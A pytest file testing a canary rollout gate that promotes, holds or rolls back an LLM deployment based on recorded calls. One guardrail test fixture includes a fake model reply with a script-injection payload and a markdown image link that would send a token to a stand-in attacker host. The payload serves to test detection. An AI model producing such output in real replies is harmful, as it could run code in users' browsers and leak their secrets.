"""Tests for progressive canary rollout promotion, hold, and rollback gate."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

import rhinotape
from rhinotape import (
    CanaryPolicy,
    CassetteBuilder,
    evaluate_canary_gate,
    render_canary_markdown,
    render_canary_text,
)
from rhinotape.cli import main


def _make_healthy_cassette(path: Path, count: int, *, latency_ms: float = 40.0) -> Path:
    builder = CassetteBuilder()
    for i in range(count):
        builder.add_openai_chat(
            f"Summarize quarterly revenue report {i}",
            reply="Quarterly revenue grew steadily across cloud and enterprise segments.",
            model="gpt-4o",
            input_tokens=120,
            output_tokens=40,
            latency_ms=latency_ms,
        )
    builder.save(path)
    return path


def test_canary_promote_when_healthy_and_sufficient(tmp_path: Path) -> None:
    base = _make_healthy_cassette(tmp_path / "base.tape.json", 12, latency_ms=45.0)
    canary = _make_healthy_cassette(tmp_path / "canary.tape.json", 12, latency_ms=48.0)

    decision = evaluate_canary_gate(base, canary, policy=CanaryPolicy(min_canary_calls=10))
    assert decision.decision == "PROMOTE"
    assert decision.canary_calls == 12
    assert decision.canary_error_rate == 0.0
    assert "Canary Gate Decision: PROMOTE" in render_canary_text(decision)
    assert main(["canary-gate", str(base), str(canary)]) == 0


def test_canary_hold_on_small_healthy_sample_and_warn_only(tmp_path: Path) -> None:
    base = _make_healthy_cassette(tmp_path / "base.tape.json", 12)
    canary = _make_healthy_cassette(tmp_path / "canary.tape.json", 3)

    decision = evaluate_canary_gate(base, canary, policy=CanaryPolicy(min_canary_calls=10))
    assert decision.decision == "HOLD"
    assert main(["canary-gate", str(base), str(canary)]) == 2
    assert main(["canary-gate", str(base), str(canary), "--warn-only"]) == 0


def test_canary_immediate_rollback_on_error_spike_or_guardrail_even_when_small(
    tmp_path: Path,
) -> None:
    base = _make_healthy_cassette(tmp_path / "base.tape.json", 10)
    err_canary = tmp_path / "err_canary.tape.json"
    b = CassetteBuilder()
    b.add_openai_chat("hello", reply="Internal server error", status_code=500, latency_ms=30.0)
    b.add_openai_chat("hi", reply="ok", latency_ms=30.0)
    b.save(err_canary)

    err_dec = evaluate_canary_gate(base, err_canary, policy=CanaryPolicy(min_canary_calls=10))
    assert err_dec.decision == "ROLLBACK"
    assert main(["canary-gate", str(base), str(err_canary)]) == 1

    xss_canary = tmp_path / "xss_canary.tape.json"
    b2 = CassetteBuilder()
    b2.add_openai_chat(
        "render profile",
        reply="Hello <script>alert(1)</script> ![leak](https://evil.example/x?token=abc)",
        latency_ms=30.0,
    )
    b2.save(xss_canary)
    guard_dec = evaluate_canary_gate(base, xss_canary, policy=CanaryPolicy(min_canary_calls=10))
    assert guard_dec.decision == "ROLLBACK"
    assert guard_dec.canary_guardrail_findings > 0


def test_canary_rollback_on_latency_cost_and_drift_markdown_json(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    base = _make_healthy_cassette(tmp_path / "base.tape.json", 10, latency_ms=40.0)
    slow_expensive = tmp_path / "bad_canary.tape.json"
    b = CassetteBuilder()
    for idx in range(10):
        b.add_openai_chat(
            f"Question {idx}",
            reply=f"Totally unrelated culinary recipe {idx} with pasta garlic olive oil!",
            model="gpt-4o",
            input_tokens=400,
            output_tokens=200,
            latency_ms=250.0,
        )
    b.save(slow_expensive)

    decision = evaluate_canary_gate(base, slow_expensive)
    assert decision.decision == "ROLLBACK"
    md = render_canary_markdown(decision)
    assert "Canary Rollout Gate: `ROLLBACK`" in md

    out_md = tmp_path / "gate.md"
    rc_md = main(["canary-gate", str(base), str(slow_expensive), "--markdown", "-o", str(out_md)])
    assert rc_md == 1
    assert "ROLLBACK" in out_md.read_text(encoding="utf-8")

    rc_json = main(["canary-gate", str(base), str(slow_expensive), "--json", "--warn-only"])
    assert rc_json == 0
    payload = json.loads(capsys.readouterr().out)
    assert payload["decision"] == "ROLLBACK"
    assert len(payload["reasons"]) >= 2


def test_canary_exports_in_all() -> None:
    for sym in (
        "CanaryGateDecision",
        "CanaryPolicy",
        "evaluate_canary_gate",
        "render_canary_markdown",
        "render_canary_text",
    ):
        assert sym in rhinotape.__all__
